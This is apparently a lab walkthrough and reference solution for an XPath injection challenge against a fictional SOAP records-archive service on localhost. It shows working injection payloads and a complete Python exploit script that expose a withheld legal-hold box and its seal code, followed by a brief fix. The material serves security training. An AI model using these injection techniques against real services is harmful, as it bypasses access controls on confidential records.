# SOAP-INS-03 · Sealed records index to a box seal code

**Goal:** read the seal code of the box of settlement correspondence held under the legal hold for employment
tribunal claim 2026/014.
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0, no variable binding.
**Way in:** `/developers/soap` lists RecordsArchive but not its operations; the WSDL declares `GetSealedIndex`, an
index for counsel, next to the documented box manifest.
**Chain:** SOAP WSDL → the Legal archives page (the hold reference) → SOAP data extraction (the withheld box) → SOAP
XPath 1.0 technique (a box number without quotes) → the seal code.

## 1. Sign in to the API

```http
POST /api/auth/token HTTP/1.1
Host: 127.0.0.1:8780
Content-Type: application/xml

<tokenRequest><username>jordan.reyes</username><password>LAB_ACCOUNT_PASSWORD</password></tokenRequest>
```

```bash
TOKEN=$(curl -s -H 'Content-Type: application/xml' --data "<tokenRequest><username>jordan.reyes</username><password>$LAB_ACCOUNT_PASSWORD</password></tokenRequest>" http://127.0.0.1:8780/api/auth/token | sed -nE 's/.*token="([^"]+)".*/\1/p')
```

The reply is `<tokenResponse token="nxc_…" expires="…"/>`; every SOAP call below sends `Authorization: Bearer $TOKEN`.

## 2. Step 1 (SOAP): what the WSDL declares

```bash
curl -s http://127.0.0.1:8780/soap/RecordsArchive?wsdl
```

Besides `CheckRetention`, `ReleaseArchive` and `GetBoxManifest` ("The documents in an open box … Boxes under a legal
hold are sealed and their manifests are not available"), the port type declares:

- `GetSealedIndex(hold)`: "For counsel: the boxes sealed under a legal hold, with their seals. hold: legal hold
  reference, for example LH-2025-02. Boxes withheld by counsel are not listed.";
- `GetMyAlerts` and `LiftHold`, not needed here.

The manifest of an open box:

```bash
curl -s http://127.0.0.1:8780/soap/RecordsArchive -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexacorp:records-centre:2012#GetBoxManifest"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema"><soap:Body><arc:GetBoxManifest><box xsi:type="xsd:int">4412</box></arc:GetBoxManifest></soap:Body></soap:Envelope>
EOF
```

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><arc:GetBoxManifestResponse xmlns:arc="urn:nexacorp:records-centre:2012"><arc:box id="BOX-4412" number="4412"/><arc:label>Accounts payable 2019 to 2020</arc:label><arc:items><arc:item doc="DOC-2024-0023">Security Metrics Report</arc:item>…</arc:items></arc:GetBoxManifestResponse></soap:Body></soap:Envelope>
```

## 3. Step 2 (page): the legal hold

Sign in to the portal as jordan.reyes and open **Documents → Legal archives** (`http://127.0.0.1:8780/documents/archives`). The
table lists the holds and their matters: LH-2025-02 Former supplier contract dispute, LH-2026-01 Employment tribunal
claim 2026/014, LH-2026-03 Orion Freight dispute. The tribunal claim's hold is **LH-2026-01**.

## 4. Step 3 (SOAP, data extraction): the withheld box

```http
POST /soap/RecordsArchive HTTP/1.1
Host: 127.0.0.1:8780
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexacorp:records-centre:2012#GetSealedIndex"
Authorization: Bearer <token>

<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <soap:Body><arc:GetSealedIndex><hold xsi:type="xsd:string">LH-2026-01</hold></arc:GetSealedIndex></soap:Body>
</soap:Envelope>
```

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><arc:GetSealedIndexResponse xmlns:arc="urn:nexacorp:records-centre:2012"><arc:hold>LH-2026-01</arc:hold><arc:count>2</arc:count><arc:boxes><arc:box id="BOX-5203" number="5203"><arc:label>Tribunal claim 2026/014: personnel file copies</arc:label><arc:series>LIT</arc:series><arc:status>sealed</arc:status><arc:sealed on="2026-02-03" by="E1015"/></arc:box><arc:box id="BOX-5207" number="5207">…grievance records…</arc:box></arc:boxes></arc:GetSealedIndexResponse></soap:Body></soap:Envelope>
```

No settlement correspondence: counsel withheld that box. `LH-2026-01'` gives `The index could not be read.` (a
broken literal). A model: `…/hold[@ref='{hold}']/box[<listed only>]`. The filter on listed boxes is a step after the
hold's predicate, so `or` inside the predicate does not reach it, but a union does: close the literal and the
predicate, select every box of the hold, and give the leftover `']/box[…]` an empty node set of its own:

```bash
curl -s http://127.0.0.1:8780/soap/RecordsArchive -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexacorp:records-centre:2012#GetSealedIndex"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema"><soap:Body><arc:GetSealedIndex><hold xsi:type="xsd:string">LH-2026-01']/box|/x[@y='</hold></arc:GetSealedIndex></soap:Body></soap:Envelope>
EOF
```

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><arc:GetSealedIndexResponse xmlns:arc="urn:nexacorp:records-centre:2012"><arc:hold>LH-2026-01']/box|/x[@y='</arc:hold><arc:count>3</arc:count><arc:boxes>…<arc:box id="BOX-8814" number="8814"><arc:label>Tribunal claim 2026/014: settlement correspondence</arc:label><arc:series>LIT</arc:series><arc:status>sealed</arc:status><arc:sealed on="2026-11-30" by="E1015"/></arc:box></arc:boxes></arc:GetSealedIndexResponse></soap:Body></soap:Envelope>
```

The withheld box is **BOX-8814, number 8814**. The hold is limited to 32 characters, so the index has no room to ask
questions about seal codes; the index never writes them.

## 5. Step 4 (SOAP, XPath 1.0 techniques): a number without quotes

```bash
curl -s http://127.0.0.1:8780/soap/RecordsArchive -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexacorp:records-centre:2012#GetBoxManifest"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema"><soap:Body><arc:GetBoxManifest><box xsi:type="xsd:int">8814</box></arc:GetBoxManifest></soap:Body></soap:Envelope>
EOF
```

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><soap:Fault><faultcode>soap:Client</faultcode><faultstring>Box 8814 is sealed under a legal hold. Its manifest is not available.</faultstring></soap:Fault></soap:Body></soap:Envelope>
```

Probe the number, sent as text (`xsi:type="xsd:int"` is checked: `box is not a valid xsd:int.`):

- `8814'` → `box is a box number such as 4412.`: quote characters are refused;
- `8814]` → `The manifest could not be read.`: a syntax error, so the value is pasted into the expression as is;
- `4412 or 1=1` → the manifest of box 4412 only: the reply writes only what belongs to the box named first.

A model: `/registry/records-archive//box[@number={box} and @status='open']/manifest/item`. A number needs no quotes,
and neither does a path: `]` closes the predicate, the box's own children are one step away, and `|/x[0` turns the
rest of the expression (`and @status='open']/manifest/item`) into a second, empty node set. The index showed that a
sealed box has a seal (`<arc:sealed on=… by=…/>`); its attributes are `seal/@*`:

```http
POST /soap/RecordsArchive HTTP/1.1
Host: 127.0.0.1:8780
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexacorp:records-centre:2012#GetBoxManifest"
Authorization: Bearer <token>

<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <soap:Body><arc:GetBoxManifest><box xsi:type="xsd:string">8814]/seal/@*|/x[0</box></arc:GetBoxManifest></soap:Body>
</soap:Envelope>
```

```bash
curl -s http://127.0.0.1:8780/soap/RecordsArchive -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexacorp:records-centre:2012#GetBoxManifest"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema"><soap:Body><arc:GetBoxManifest><box xsi:type="xsd:string">8814]/seal/@*|/x[0</box></arc:GetBoxManifest></soap:Body></soap:Envelope>
EOF
```

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><arc:GetBoxManifestResponse xmlns:arc="urn:nexacorp:records-centre:2012"><arc:box id="BOX-8814" number="8814"/><arc:label>Tribunal claim 2026/014: settlement correspondence</arc:label><arc:items><arc:item>2026-11-30</arc:item><arc:item>E1015</arc:item><arc:item>SC-&lt;per-reset code&gt;</arc:item></arc:items></arc:GetBoxManifestResponse></soap:Body></soap:Envelope>
```

The seal date, the officer, and the seal code (new after every reset); `8814]/seal/@code|/x[0` returns the code alone.
The lab is solved.

## 6. The fix

The patched build accepts only a legal hold reference (`^LH-\d{4}-\d{2}$`), quoted with `DOMXPath::quote()`, and only a
box number (`^\d{1,6}$`), cast to an integer; withheld and sealed boxes are filtered in code as well. Step 3 and step
4 both answer a Client fault, and the seal code never leaves the service.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""SOAP-INS-03 reference solution: sealed records index to a box seal code.

1. SOAP: the RecordsArchive WSDL (/soap/RecordsArchive?wsdl) declares GetSealedIndex(hold), which /developers/soap
   does not mention, next to the documented GetBoxManifest(box).
2. Page: /documents/archives lists the legal holds; the employment tribunal claim 2026/014 is LH-2026-01.
3. SOAP, data extraction: the hold is quoted in hold[@ref='…']/box[@listed='true']. LH-2026-01']/box|/x[@y='
   lists every box of the hold, including the one counsel withheld from the index (settlement correspondence).
4. SOAP, XPath 1.0 techniques: GetBoxManifest pastes the box number into box[@number=…] without quotes and refuses
   quote characters. ] closes the predicate, /seal/@* continues the path to the box's seal, and |/x[0 sets the
   rest of the expression aside: the reply lists the seal's attributes, the seal code among them.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "SOAP-INS-03"
USERNAME = "jordan.reyes"
SERVICE = "/soap/RecordsArchive"
NS = "urn:nexacorp:records-centre:2012"
MATTER = "Employment tribunal claim 2026/014"
TARGET_LABEL = "settlement correspondence"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    """Bearer token for the SOAP service, a cookie session for the portal pages."""

    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.actions = {}
        self.pages = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.api = urllib.request.build_opener()

    def http(self, method, path, body=None, headers=None, page=False):
        req = urllib.request.Request(self.base + path, data=body.encode("utf-8") if body is not None else None,
                                     method=method, headers=headers or {})
        try:
            with (self.pages if page else self.api).open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def soap(self, operation, parts):
        """An RPC/encoded call; parts: [(name, text)], written as XML text typed xsd:string."""
        accessors = "".join(f'<{name} xsi:type="xsd:string">{html.escape(text, quote=False)}</{name}>'
                            for name, text in parts)
        envelope = ('<?xml version="1.0" encoding="utf-8"?>'
                    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" '
                    f'xmlns:arc="{NS}" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" '
                    'xmlns:xsd="http://www.w3.org/2001/XMLSchema">'
                    f"<soap:Body><arc:{operation}>{accessors}</arc:{operation}></soap:Body></soap:Envelope>")
        return self.http("POST", SERVICE, envelope, {"Content-Type": "text/xml; charset=utf-8",
                                                     "SOAPAction": f'"{self.actions[operation]}"',
                                                     "Authorization": f"Bearer {self.token}"})


def fault(text):
    m = re.search(r"<faultstring>([^<]*)</faultstring>", text)
    return html.unescape(m.group(1)) if m else None


def boxes(text):
    """The boxes of a GetSealedIndex reply: (id, number, label)."""
    found = []
    for attrs, inner in re.findall(r"<(?:\w+:)?box\s([^>]*)>(.*?)</(?:\w+:)?box>", text, re.S):
        ident = re.search(r'id="([^"]*)"', attrs)
        number = re.search(r'number="([^"]*)"', attrs)
        label = re.search(r"<(?:\w+:)?label>([^<]*)<", inner)
        found.append((ident.group(1) if ident else "", number.group(1) if number else "",
                      html.unescape(label.group(1)) if label else ""))
    return found


def items(text):
    return [html.unescape(t) for t in re.findall(r"<(?:\w+:)?item(?:\s[^>]*)?>([^<]*)</(?:\w+:)?item>", text)]


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)

    status, text = c.http("POST", "/api/auth/token",
                          f"<tokenRequest><username>{USERNAME}</username><password>{html.escape(args.password)}"
                          "</password></tokenRequest>", {"Content-Type": "application/xml"})
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    c.token = token.group(1)
    log(f"API token for {USERNAME}")

    # Step 1 (SOAP): the WSDL declares more operations than the developer page describes.
    status, wsdl = c.http("GET", SERVICE + "?wsdl")
    c.actions = dict((name, action) for action, name in re.findall(r'soapAction="([^"]*#(\w+))"', wsdl))
    if status != 200 or not {"GetSealedIndex", "GetBoxManifest"} <= set(c.actions):
        finish(False, reason=f"the RecordsArchive WSDL does not declare GetSealedIndex (HTTP {status})")
    log(f"WSDL operations: {sorted(c.actions)}")

    # Step 2 (page): the legal holds, by matter.
    status, text = c.http("GET", "/login", page=True)
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"username": USERNAME, "password": args.password, "csrf_token": csrf.group(1)})
    status, text = c.http("POST", "/login", form, {"Content-Type": "application/x-www-form-urlencoded"}, page=True)
    if status != 200 or 'name="password"' in text:
        finish(False, reason=f"portal sign-in failed (HTTP {status})")
    status, page = c.http("GET", "/documents/archives", page=True)
    holds = {}
    for row in re.findall(r"<tr>(.*?)</tr>", page, re.S):
        ref = re.search(r'href="/documents/archives/(LH-[\w-]+)"', row)
        if ref:
            holds[ref.group(1)] = re.sub(r"\s+", " ", html.unescape(re.sub(r"<[^>]+>", " ", row))).strip()
    hold = next((ref for ref, row in holds.items() if MATTER.lower() in row.lower()), None)
    if not hold:
        finish(False, reason=f"no legal hold for {MATTER} on /documents/archives (HTTP {status})")
    log(f"legal holds: {sorted(holds)}; {MATTER} is {hold}")

    # Step 3 (SOAP, data extraction): the index lists only the boxes counsel has not withheld.
    status, reply = c.soap("GetSealedIndex", [("hold", hold)])
    listed = boxes(reply)
    log(f"GetSealedIndex({hold}): HTTP {status} {[b[0] for b in listed]}")
    payload = f"{hold}']/box|/x[@y='"
    status, reply = c.soap("GetSealedIndex", [("hold", payload)])
    every = boxes(reply)
    log(f"GetSealedIndex({payload!r}): HTTP {status} {fault(reply) or [b[0] for b in every]}")
    withheld = [b for b in every if b not in listed]
    target = next((b for b in withheld if TARGET_LABEL in b[2].lower()), withheld[0] if withheld else None)
    if status != 200 or target is None:
        finish(False, reason=f"the index lists no withheld box (HTTP {status} {fault(reply)})")
    box_id, number, label = target
    log(f"withheld: {box_id} number {number} '{label}'")

    # Step 4 (SOAP, XPath 1.0 techniques): the box number is pasted in without quotes.
    status, reply = c.soap("GetBoxManifest", [("box", number)])
    log(f"GetBoxManifest({number}): HTTP {status} {fault(reply) or items(reply)}")
    payload = f"{number}]/seal/@*|/x[0"
    status, reply = c.soap("GetBoxManifest", [("box", payload)])
    values = items(reply)
    log(f"GetBoxManifest({payload!r}): HTTP {status} {fault(reply) or values}")
    seal = next((v for v in values if re.fullmatch(r"SC-[A-Z0-9]+", v)), None)
    if status != 200 or not seal:
        finish(False, reason=f"the seal is not readable (HTTP {status} {fault(reply)})")
    finish(True, hold=hold, box=box_id, seal_code=seal)


if __name__ == "__main__":
    main()
```
